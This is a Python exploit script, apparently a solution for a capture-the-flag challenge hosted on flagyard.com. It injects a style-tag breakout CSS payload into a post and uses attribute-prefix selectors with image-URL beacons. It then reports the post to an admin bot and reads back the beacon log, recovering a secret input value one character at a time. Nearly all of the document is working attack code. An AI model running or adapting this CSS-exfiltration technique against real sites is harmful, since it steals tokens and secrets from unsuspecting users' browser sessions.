import requests, time, sys, string

BASE = "http://k23cb3ed9be5ca4145b79cab0f5dab33a.playat.flagyard.com"
s = requests.Session()

def req(method, url, **kw):
    for _ in range(12):
        try:
            return s.request(method, url, timeout=15, **kw)
        except Exception as e:
            print("retry", method, url, e, flush=True)
            time.sleep(1.5)
    raise RuntimeError("giving up on " + url)

req("GET", BASE + "/")

def esc(c):
    return c.replace('\\', '\\\\').replace('"', '\\"')

FULL_CHARSET = string.ascii_letters + string.digits + "{}_-.:/,+=!?@#$%^&*()[]|~`';\" "

def one_shot(prefix, charset=FULL_CHARSET):
    r = req("POST", BASE + "/post", data={"title": "p", "body": "p"}, allow_redirects=False)
    nid = int(r.headers["Location"].rsplit("/", 1)[-1]) + 1
    rules = []
    for i, c in enumerate(charset):
        val = esc(prefix) + esc(c)
        rules.append(f'body:has(*[value^="{val}"]:not([name="id"])){{background-image:url(/px/{nid}?c={i})}}')
    # also test exact-match (end of string) simultaneously via a different property to avoid cascade collision
    exact_sel = f'body:has(*[value="{esc(prefix)}"]:not([name="id"]))'
    rules.append(f'{exact_sel}{{border-image-source:url(/px/{nid}?c=EXACT)}}')
    css = "".join(rules)
    payload = f'/* </style><style>{css}</style><style> */ x{{color:red}}'
    r2 = req("POST", BASE + "/post", data={"title": "p", "body": "p", "css": payload}, allow_redirects=False)
    got = int(r2.headers["Location"].rsplit("/", 1)[-1])
    assert got == nid, (got, nid)
    req("POST", BASE + "/report", data={"id": got})
    time.sleep(3)
    data = req("GET", f"{BASE}/post/{got}/views").json()
    hits = []
    exact = False
    for e in data:
        if "?c=" in e["beacon"]:
            val = e["beacon"].split("?c=")[1]
            if val == "EXACT":
                exact = True
            else:
                hits.append(charset[int(val)])
    return hits, exact

def main():
    prefix = sys.argv[1] if len(sys.argv) > 1 else ""
    max_iters = 200
    stuck_count = 0
    for it in range(max_iters):
        hits, exact = one_shot(prefix)
        if exact:
            print("COMPLETE MATCH (exact) FOUND:", repr(prefix), flush=True)
            return
        if not hits:
            stuck_count += 1
            print(f"  no hit (attempt {stuck_count}) at prefix={prefix!r}", flush=True)
            if stuck_count >= 20:
                print("STUCK at", repr(prefix), flush=True)
                return
            continue
        stuck_count = 0
        if len(hits) > 1:
            print("multiple hits:", hits, "-> taking first", flush=True)
        prefix += hits[0]
        print("progress:", repr(prefix), flush=True)
    print("FINAL (max iters):", repr(prefix), flush=True)

if __name__ == "__main__":
    main()
